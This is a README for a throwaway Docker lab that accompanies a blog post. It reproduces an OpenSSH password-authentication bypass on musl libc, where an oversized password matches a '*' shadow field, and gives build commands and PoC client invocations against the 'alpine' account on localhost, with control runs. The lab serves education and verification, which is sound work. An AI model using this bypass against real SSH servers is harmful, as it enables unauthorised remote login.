# SSHole lab (CVE-2026-123158)

A throwaway lab for the post **[SSHole: when a 300-character password is the
password](../../content/blog/sshole-long-password-auth-bypass.mdx)**. It
reproduces the real OpenSSH password authentication bypass on musl libc without
PAM, and gives you a PoC client plus a tool to see what `crypt()` actually does.

> **For local, authorised, educational use only.** This is a real,
> CISA-KEV-listed vulnerability. Everything here binds to `127.0.0.1`. Run the
> PoC only against this lab or a host you have written permission to test.

## The mechanism

Non-PAM `sshd` checks a password by hashing the attempt with `crypt()` and
comparing it to the account's `/etc/shadow` field. For an account whose field is
just `*` — a key-only account with no password set — the field is too short to
hold a salt, so `sshd` **borrows the `$5$`/`$6$` salt of another account**.

musl's `crypt()` returns the literal string `*` as an error indicator when the
key (password) is **over 256 bytes**. So the "hash" of a 257–1024 byte password
is `*`, which equals the target account's `*` field — the comparison matches and
the login is accepted.

All of these must hold:

| Condition | This lab |
| --- | --- |
| musl libc | Alpine base |
| OpenSSH < 10.6p2, non-PAM path | pinned `10.3_p1-r1`, `UsePAM no` |
| `PasswordAuthentication yes` | set |
| target account with `*` in shadow | `alpine` |
| a second account with a real `$5$`/`$6$` hash (salt donor) | `authsource` |

`!`-locked accounts are **not** affected — only `*`.

## Why the first cut of this lab didn't fire

Two reasons, both now fixed: (1) a current `alpine:3.19` already ships the
**patched** OpenSSH, so `apk add openssh` handed back a fixed binary — you need a
**pre-fix** package pinned by version; (2) the bug needs **two** accounts (a `*`
target *and* a `$6$` salt donor), not a lone `root:*`.

## Files

| File | What it is |
| --- | --- |
| `Dockerfile` | Extends the upstream prebuilt vulnerable image and adds `check_crypt` (the pre-fix apk is no longer on Alpine's CDN). |
| `sshole_poc.py` | Paramiko client: sends a 300-char password (twice by default) and runs a command on success. |
| `check_crypt.c` | Prints what musl's `crypt()` returns for an oversized password against a `$6$` salt. |

## Run it

The vulnerable server is the upstream prebuilt image: Alpine removed the pre-fix
OpenSSH package from its CDN, so it can no longer be installed with `apk` (the
fetch 404s). Our `Dockerfile` bases off that image and adds `check_crypt`, so the
usual commands still work:

```bash
cd labs/sshole

docker build -t sshole-lab .
docker rm -f sshole-lab 2>/dev/null
docker run -d --name sshole-lab -p 127.0.0.1:8222:22 sshole-lab

# Confirm the conditions: alpine locked to "*", authsource has a real hash.
docker exec -it sshole-lab grep -E '^(alpine|authsource):' /etc/shadow
```

If you'd rather not add `check_crypt` and just want the vulnerable server, run
the upstream image directly (same account layout, so the client below is
unchanged):

```bash
docker run --rm -d --name sshole-lab -p 127.0.0.1:8222:22 ghcr.io/leonjza/sshhole-lab:latest
```

Both pull a third-party image referenced from the NVD entry; you can read its
source at https://github.com/leonjza/sshhole-lab first.

## The exploit, and the controls

```bash
python -m venv .venv
. .venv/bin/activate            # Windows: .venv\Scripts\activate
pip install paramiko

# The bypass: oversized password against the "*" account — should SUCCEED.
python sshole_poc.py --host 127.0.0.1 --port 8222 --user alpine --cmd id

# Control 1 — the salt donor has a REAL hash, so the same password must FAIL:
python sshole_poc.py --host 127.0.0.1 --port 8222 --user authsource --cmd id

# Control 2 — a normal-length password against alpine must also FAIL:
python sshole_poc.py --host 127.0.0.1 --port 8222 --user alpine --cmd id --length 12
```

The client sends the long password twice by default (`--attempts 2`) — the
bypass often needs a second try. Read `docker logs sshole-lab` to watch sshd's
view: a vulnerable build logs `Accepted password for alpine`.

See the root cause from inside the target's own libc:

```bash
docker exec -it sshole-lab check_crypt
```

On the vulnerable musl build it prints that `crypt(300*'A', "$6$…")` returns `*`.

## Behind a corporate TLS proxy?

If `docker build` fails with `certificate verify failed` while `apk` installs
the compiler for `check_crypt`, your network runs a TLS-inspecting proxy whose
root CA the container doesn't trust. Two fixes:

1. **Fetch over HTTP (already the default here).** The Dockerfile rewrites
   `/etc/apk/repositories` to `http://`. `apk` still verifies package signatures
   cryptographically, so this is safe for a lab and avoids the intercepted TLS.

2. **Trust your org's root CA (needed if HTTP is also blocked, or you want
   HTTPS).** Export the proxy's root CA from your host and append it to the
   image's bundle *before* any `apk` call — appending directly avoids the
   chicken-and-egg of needing `apk` to install the certs first:

   ```bash
   cp /usr/local/share/ca-certificates/<your-org-root-ca>.crt ./corp-root-ca.crt
   ```

   ```dockerfile
   COPY corp-root-ca.crt /tmp/corp-root-ca.crt
   RUN cat /tmp/corp-root-ca.crt >> /etc/ssl/cert.pem
   ```

## Clean up

```bash
docker rm -f sshole-lab
```

## References

- CVE-2026-123158 — https://nvd.nist.gov/vuln/detail/CVE-2026-123158
- Alpine advisory — https://alpinelinux.org/posts/2026-11-05-openssh-password-authentication-bypass/
- OpenSSH fix (10.6p2) — https://github.com/openssh/openssh-portable/commit/4353fdc43ef646c43a8dda7025cc1a898caf1482
- Reproduction lab (conditions adapted from) — https://github.com/leonjza/sshhole-lab
